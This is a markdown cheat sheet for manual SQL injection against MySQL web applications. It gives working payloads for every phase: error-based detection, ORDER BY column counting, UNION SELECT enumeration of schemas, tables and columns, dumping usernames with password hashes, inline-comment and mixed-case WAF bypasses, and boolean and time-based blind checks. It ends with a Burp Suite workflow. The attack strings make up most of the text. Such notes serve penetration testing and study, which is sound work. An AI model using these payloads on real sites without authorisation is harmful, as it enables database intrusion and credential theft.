# SQL Injection — Manual Exploitation (MySQL)

Tags: `#sqli` `#mysql` `#web`

---

## Phase 1 — Detection

### Break the query

```
'
```

If the app has something like:
```sql
SELECT * FROM users WHERE username = '$input';
```

It becomes:
```sql
SELECT * FROM users WHERE username = ''';
```

Error returned → high probability of SQLi.

### Confirm with comment

```
'-- -
```

- `'` closes the string
- `--` comments out the rest of the query
- `-` (space) required in MySQL

If behavior changes → vulnerability confirmed.

---

## Phase 2 — Count Columns

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
```

Keep incrementing until an error appears.
If `ORDER BY 5` fails → the query returns 4 columns.

---

## Phase 3 — UNION SELECT

With 4 columns confirmed:

```sql
' UNION SELECT 1,2,3,4-- -
```

The numbers that appear in the page output are the injectable columns.

### Find visible columns

```sql
' UNION SELECT NULL,NULL,NULL,NULL-- -
' UNION SELECT 'A',NULL,NULL,NULL-- -  ← change one at a time
```

---

## Phase 4 — Enumeration

### Current database

```sql
' UNION SELECT database(),NULL,NULL,NULL-- -
```

### All databases

```sql
' UNION SELECT group_concat(schema_name) FROM information_schema.schemata-- -
```

### Tables in a database

```sql
' UNION SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='target_db'-- -
```

### Columns in a table

```sql
' UNION SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema='target_db' AND table_name='users'-- -
```

---

## Phase 5 — Data Extraction

```sql
' UNION SELECT group_concat(username,':',password) FROM users-- -
```

Expected result:
```
admin:5f4dcc3b5aa765d61d8327deb882cf99,john:81dc9bdb52d04dc20036dbd8313ed055
```

If `group_concat` fails with one visible column:
```sql
' UNION SELECT null, username || ':' || password FROM users-- -
```

---

## Phase 6 — Basic WAF Bypasses

### Inline comments

```sql
UN/**/ION SEL/**/ECT
```

### Mixed case

```sql
UnIoN SeLeCt
```

---

## Phase 7 — Blind SQLi (No Visible Output)

### Boolean-based

```sql
' AND 1=1-- -   ← normal page
' AND 1=2-- -   ← different response
```

If behavior differs → confirms blind SQLi.

### Time-based

```sql
' AND SLEEP(5)-- -
```

If page takes 5 seconds → vulnerable.

---

## Burp Suite Workflow

1. Intercept the request containing the injectable parameter
2. Send to Repeater (`Ctrl+R`)
3. Modify the parameter value
4. Test each phase manually
5. Once confirmed → automate with `sqlmap` if needed

---

## Professional Mental Model

Before attacking any parameter ask:

1. Is it a string or numeric value?
2. Are there quotes?
3. Are errors visible?
4. How many columns?
5. Can I use UNION?
6. Is it blind?
7. What database engine?

> **Amateur:** copies payloads.
> **Professional:** understands which part of the query they are manipulating.
